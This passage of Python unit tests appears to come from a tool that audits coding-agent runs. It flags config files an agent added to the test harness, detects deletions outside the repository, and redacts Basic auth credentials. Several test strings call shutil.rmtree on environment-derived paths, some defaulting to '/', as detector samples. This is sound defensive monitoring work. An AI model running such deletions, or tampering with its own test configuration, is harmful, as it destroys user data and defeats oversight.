        for cmd in ("python -m pytest -p no:cacheprovider tests", "python -m pytest -o cache_dir=.cache tests",
                    "python -m pytest -k plugin tests"):
            dynamic.parse_command(cmd)

    def test_pytest_config_file_is_harness(self):
        from notary_lib import dynamic
        self.assertEqual(dynamic.config_files(["python", "-m", "pytest", "-c", "ci/pytest.cfg", "tests"]),
                         ["ci/pytest.cfg"])
        self.assertEqual(dynamic.config_files(["python", "-m", "pytest", "--config-file=ci/a.ini"]), ["ci/a.ini"])
        self.assertEqual(dynamic.config_files(["npx", "jest", "--config", "jest.ci.js"]), ["jest.ci.js"])

    @unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
    def test_agent_added_config_file_makes_the_run_agent_controlled(self):
        sc = self.scenario("r6_config_file")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        trust = report["dynamic"]["runs"][0]["trust"]
        self.assertIn("ci/pytest.cfg", [f["path"] for f in trust["agent_controlled_files"]])
        self.assertIn("agent_controlled_tests", trust["reasons"])

    def test_environment_based_deletions_are_blocking(self):
        from notary_lib import pyscan
        risky = {
            "from os import environ\nfrom shutil import rmtree\n\ndef test_x():\n    rmtree(environ.get('TMPX', 'x'))\n",
            "import os, shutil\n\ndef test_x():\n    target = os.environ.get('TMPX', '/')\n    shutil.rmtree(target)\n",
            "import os, shutil\nTARGET = os.environ.get('TMPX', 'x')\n\ndef test_x():\n    shutil.rmtree(TARGET)\n",
            "import os as o, shutil as s\n\ndef test_x():\n    s.rmtree(o.environ.get('TMPX', 'x'))\n",
            "import os, shutil\n\ndef test_x():\n    shutil.rmtree(path=os.environ.get('TMPX', 'x'))\n",
            "import os, shutil\n\ndef test_x():\n    shutil.rmtree(os.environ.get('TMPX', '/'))\n",
        }
        for number, src in enumerate(sorted(risky)):
            result = pyscan.analyze("tests/test_d%d.py" % number, src)
            kinds = [(s["kind"], s["blocking"]) for s in result.suspicious]
            self.assertIn(("deletion_outside_repository", True), kinds, src)
        safe = ("import shutil, tempfile\n\ndef test_x():\n    tmp = tempfile.mkdtemp()\n    shutil.rmtree(tmp)\n",
                "import os, shutil, tempfile\n\ndef test_x():\n    tmp = tempfile.mkdtemp(dir=os.environ.get('TMPDIR'))\n"
                "    shutil.rmtree(tmp)\n")
        for src in safe:
            result = pyscan.analyze("tests/test_safe.py", src)
            self.assertNotIn("deletion_outside_repository", [s["kind"] for s in result.suspicious], src)

    @unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
    def test_deletion_three_imports_deep_blocks_the_run(self):
        sc = self.scenario("r6_deep_delete")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc), expect=3)
        self.assertEqual(report["dynamic"]["state"], "blocked")
        blocking = report["dynamic"]["preflight"]["blocking"]
        self.assertIn("app/cleanup.py", [b["path"] for b in blocking])

    def test_basic_authorization_without_digits_is_redacted(self):
        import base64
        from notary_lib.sanitize import sanitize
        value = base64.b64encode(b"tester" + b":" + b"alice").decode("ascii")
        self.assertNotRegex(value, r"[0-9+/=]")
        for text in ("Authorization: Basic " + value, "curl -H 'authorization: basic %s' host" % value,
                     "headers = {'Authorization': 'Basic %s'}" % value):
            self.assertNotIn(value, sanitize(text)["text"], text)
        for prose in ("Basic usage of the module", "basic authentication is supported", "The basic workflow"):
            self.assertEqual(sanitize(prose)["text"], prose)
